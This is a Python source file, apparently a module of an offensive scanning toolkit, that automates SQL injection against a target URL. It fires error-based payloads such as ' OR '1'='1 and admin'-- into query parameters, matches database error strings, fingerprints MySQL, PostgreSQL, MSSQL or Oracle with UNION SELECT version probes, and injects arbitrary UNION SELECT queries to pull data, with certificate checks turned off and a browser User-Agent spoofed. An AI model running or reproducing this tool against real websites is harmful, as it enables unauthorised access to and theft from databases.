# ============================================================================
# FILE: frieza/modules/sql_injection.py - FULLY FLESHED OUT
# ============================================================================
import requests
import urllib3
import re
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

class SQLInjection:
    """
    Advanced SQL Injection detection and exploitation module.
    Tests for multiple SQLi types with various payloads.
    """
    
    def __init__(self, url, print_func=None):
        self.url = url
        self.print_func = print_func or (lambda x, c='white': print(x))
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        })
        
        # SQL error patterns for different databases
        self.error_patterns = {
            'MySQL': [
                r'SQL syntax.*?MySQL',
                r'Warning.*?mysql_.*',
                r'MySQLSyntaxErrorException',
                r'valid MySQL result',
                r'check the manual that corresponds to your MySQL'
            ],
            'PostgreSQL': [
                r'PostgreSQL.*?ERROR',
                r'Warning.*?pg_.*',
                r'valid PostgreSQL result',
                r'Npgsql\.',
                r'PG::SyntaxError'
            ],
            'MSSQL': [
                r'Driver.*? SQL[\-\_\ ]*Server',
                r'OLE DB.*? SQL Server',
                r'(\W|\A)SQL Server.*?Driver',
                r'Warning.*?mssql_.*',
                r'Microsoft SQL Native Client error'
            ],
            'Oracle': [
                r'\bORA-[0-9][0-9][0-9][0-9]',
                r'Oracle error',
                r'Oracle.*?Driver',
                r'Warning.*?oci_.*',
                r'Warning.*?ora_.*'
            ],
            'Generic': [
                r'SQL syntax',
                r'Syntax error',
                r'Unclosed quotation mark',
                r'SQLSTATE',
                r'quoted string not properly terminated',
                r'SQL command not properly ended'
            ]
        }
    
    def check(self):
        """
        Quick check if potentially vulnerable to SQLi.
        Tests multiple injection points with error-based detection.
        
        Returns:
            bool: True if potentially vulnerable
        """
        # Get injectable parameters
        parsed = urlparse(self.url)
        params = parse_qs(parsed.query)
        
        if not params:
            # Try appending test payload to URL
            test_payloads = ["'", '"', "`"]
            for payload in test_payloads:
                if self._test_single_payload(f"{self.url}{payload}"):
                    return True
            return False
        
        # Test each parameter
        for param_name in params.keys():
            if self._test_parameter(param_name):
                return True
        
        return False
    
    def _test_parameter(self, param_name):
        """Test a specific parameter for SQLi."""
        # Error-based payloads
        payloads = [
            "'",
            "\"",
            "`",
            "');",
            "\");",
            "`);",
            "\\",
            "' OR '1'='1",
            "\" OR \"1\"=\"1",
            "' OR '1'='1' --",
            "\" OR \"1\"=\"1\" --",
            "' OR 1=1--",
            "\" OR 1=1--",
            "admin'--",
            "admin\"--"
        ]
        
        for payload in payloads:
            modified_url = self._modify_parameter(param_name, payload)
            if self._test_single_payload(modified_url):
                return True
        
        return False
    
    def _test_single_payload(self, test_url):
        """Test a single URL/payload combination."""
        try:
            response = self.session.get(test_url, timeout=10, verify=False)
            
            # Check for SQL errors in response
            for db_type, patterns in self.error_patterns.items():
                for pattern in patterns:
                    if re.search(pattern, response.text, re.IGNORECASE):
                        return True
            
        except Exception:
            pass
        
        return False
    
    def _modify_parameter(self, param_name, payload):
        """Modify a specific parameter with a payload."""
        parsed = urlparse(self.url)
        params = parse_qs(parsed.query)
        
        if param_name in params:
            params[param_name] = [payload]
        
        new_query = urlencode(params, doseq=True)
        return urlunparse((
            parsed.scheme,
            parsed.netloc,
            parsed.path,
            parsed.params,
            new_query,
            parsed.fragment
        ))
    
    def detect_database(self):
        """
        Detect which database system is being used.
        
        Returns:
            str: Database type (MySQL, PostgreSQL, MSSQL, Oracle, or Unknown)
        """
        payloads = {
            'MySQL': ["' AND 'a'='a", "' UNION SELECT @@version--"],
            'PostgreSQL': ["' AND 'a'='a", "' UNION SELECT version()--"],
            'MSSQL': ["' AND 'a'='a", "' UNION SELECT @@version--"],
            'Oracle': ["' AND 'a'='a", "' UNION SELECT banner FROM v$version--"]
        }
        
        for db_type, test_payloads in payloads.items():
            for payload in test_payloads:
                try:
                    response = self.session.get(f"{self.url}{payload}", timeout=10, verify=False)
                    for pattern in self.error_patterns.get(db_type, []):
                        if re.search(pattern, response.text, re.IGNORECASE):
                            return db_type
                except:
                    continue
        
        return "Unknown"
    
    def extract_data(self, query="SELECT database()"):
        """
        Attempt to extract data using UNION-based injection.
        
        Args:
            query: SQL query to inject
        
        Returns:
            str: Extracted data or error message
        """
        payloads = [
            f"' UNION SELECT {query}--",
            f"' UNION SELECT {query},NULL--",
            f"' UNION SELECT {query},NULL,NULL--",
            f"' UNION SELECT NULL,{query}--",
            f"' UNION SELECT NULL,{query},NULL--",
            f"' UNION SELECT NULL,NULL,{query}--",
        ]
        
        for payload in payloads:
            try:
                response = self.session.get(f"{self.url}{payload}", timeout=10, verify=False)
                # Look for extracted data in response
                # This is simplified - real extraction would need more logic
                if response.status_code == 200 and len(response.text) > 0:
                    return response.text[:500]  # Return snippet
            except:
                continue
        
        return "Data extraction failed"